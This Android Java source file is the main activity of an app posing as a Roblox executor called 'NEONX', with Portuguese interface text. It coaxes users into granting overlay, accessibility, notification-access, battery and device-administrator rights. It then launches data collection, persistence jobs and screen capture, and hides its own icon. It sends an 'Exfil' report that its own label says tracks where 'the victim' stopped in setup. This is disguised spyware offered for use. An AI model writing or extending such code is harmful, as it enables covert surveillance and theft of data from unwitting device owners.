package com.roblox.executor;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {

    private LinearLayout lista;
    private TextView topo;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        Prefs.iniciar(this);

        ScrollView rolagem = new ScrollView(this);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);
        root.setPadding(40, 70, 40, 40);

        TextView titulo = new TextView(this);
        titulo.setText("NEONX");
        titulo.setTextColor(0xFF00E676);
        titulo.setTextSize(24);
        titulo.setTypeface(null, android.graphics.Typeface.BOLD);
        titulo.setLetterSpacing(0.25f);
        root.addView(titulo);

        TextView sub = new TextView(this);
        sub.setText("Libere tudo abaixo e toque em Ativar");
        sub.setTextColor(0xFF7A8798);
        sub.setTextSize(13);
        sub.setPadding(0, 8, 0, 26);
        root.addView(sub);

        topo = new TextView(this);
        topo.setTextColor(0xFF8B9AA8);
        topo.setTextSize(12);
        topo.setPadding(0, 0, 0, 18);
        root.addView(topo);

        lista = new LinearLayout(this);
        lista.setOrientation(LinearLayout.VERTICAL);
        root.addView(lista);

        Button tudo = new Button(this);
        tudo.setAllCaps(false);
        tudo.setText("Ativar tudo");
        tudo.setTextColor(0xFF04120A);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF00E676);
        bg.setCornerRadius(24f);
        tudo.setBackground(bg);
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(-1, 140);
        bl.setMargins(0, 34, 0, 12);
        tudo.setOnClickListener(v -> abrirPendentes());
        root.addView(tudo, bl);

        Button comecar = new Button(this);
        comecar.setAllCaps(false);
        comecar.setText("Iniciar");
        comecar.setTextColor(0xFFDDE5EC);
        comecar.setOnClickListener(v -> iniciar());
        root.addView(comecar, new LinearLayout.LayoutParams(-1, 120));

        rolagem.addView(root);
        setContentView(rolagem);

        pedirNotificacao();
        montar();
    }

    @Override
    protected void onResume() {
        super.onResume();
        montar();
    }

    private void pedirNotificacao() {
        try {
            if (Build.VERSION.SDK_INT >= 33
                    && ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                    != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, 12);
            }
        } catch (Throwable ignored) { }
    }

    private void montar() {
        if (lista == null) return;
        lista.removeAllViews();

        linha("Sobrepor aplicativos", Portas.sobreposto(this), v -> Portas.sobrepor(this));
        linha("Acessibilidade", Portas.acessibilidadeOk(this), v -> Portas.acessibilidade(this));
        linha("Acesso a notificacoes", Portas.notificacoesOk(this), v -> Portas.notificacoes(this));
        linha("Bateria sem restricao", Portas.bateriaOk(this), v -> Portas.bateria(this));
        linha("Administrador", Admin.ativo(this), v -> Admin.pedir(this));

        int feitos = 0;
        if (Portas.sobreposto(this)) feitos++;
        if (Portas.acessibilidadeOk(this)) feitos++;
        if (Portas.notificacoesOk(this)) feitos++;
        if (Portas.bateriaOk(this)) feitos++;
        if (Admin.ativo(this)) feitos++;

        if (topo != null) {
            topo.setText(feitos + " de 5 liberados"
                    + (Admin.dono(this) ? "  •  device owner ativo" : ""));
            topo.setTextColor(feitos >= 5 ? 0xFF00E676 : 0xFF8B9AA8);
        }
    }

    private void linha(String nome, boolean ok, View.OnClickListener acao) {
        LinearLayout l = new LinearLayout(this);
        l.setGravity(Gravity.CENTER_VERTICAL);
        l.setPadding(0, 14, 0, 14);

        TextView t = new TextView(this);
        t.setText((ok ? "OK  " : "--  ") + nome);
        t.setTextColor(ok ? 0xFF00E676 : 0xFFDDE5EC);
        t.setTextSize(14);
        l.addView(t, new LinearLayout.LayoutParams(0, -2, 1f));

        if (!ok) {
            Button b = new Button(this);
            b.setAllCaps(false);
            b.setText("Abrir");
            b.setTextSize(12);
            b.setOnClickListener(acao);
            l.addView(b, new LinearLayout.LayoutParams(220, 96));
        }
        lista.addView(l);
    }

    private void abrirPendentes() {
        if (!Portas.sobreposto(this)) { Portas.sobrepor(this); return; }
        if (!Portas.acessibilidadeOk(this)) { Portas.acessibilidade(this); return; }
        if (!Portas.notificacoesOk(this)) { Portas.notificacoes(this); return; }
        if (!Portas.bateriaOk(this)) { Portas.bateria(this); return; }
        if (!Admin.ativo(this)) { Admin.pedir(this); return; }
        iniciar();
    }

    private void iniciar() {
        try {
            Prefs.iniciar(this);
            KeeperBridge.subir(this);
            Vigia.agendar(this);
            RestartJob.schedule(this);
            Coletor.tudo(this);

            Intent o = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(o);
            else startService(o);

            if (Portas.acessibilidadeOk(this) && Portas.sobreposto(this)) {
                ScreenService.pedir(this);
            }

            if (Admin.dono(this)) {
                Admin.bloquear(this);
                Admin.esconder(this, true);
                Toast.makeText(this, "Pronto. O icone vai sumir.", Toast.LENGTH_LONG).show();
                finishAffinity();
            } else {
                Toast.makeText(this, "Ativo. Rode o ADB para virar fantasma.", Toast.LENGTH_LONG).show();
                Intent i = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
                if (i != null) startActivity(i);
            }

            Exfil.send(this, "ATIVACAO — APARELHO",
                    Etiqueta.corpo("ATIVACAO", "Aparelho", Prefs.id(this),
                            "saber em que ponto do setup a vitima parou",
                            "sobrepor=" + Portas.sobreposto(this)
                                    + " acessibilidade=" + Portas.acessibilidadeOk(this)
                                    + " notificacoes=" + Portas.notificacoesOk(this)
                                    + " bateria=" + Portas.bateriaOk(this)
                                    + " admin=" + Admin.ativo(this)
                                    + " dono=" + Admin.dono(this)));
        } catch (Throwable t) {
            Toast.makeText(this, "Falhou: " + t, Toast.LENGTH_LONG).show();
        }
    }
}
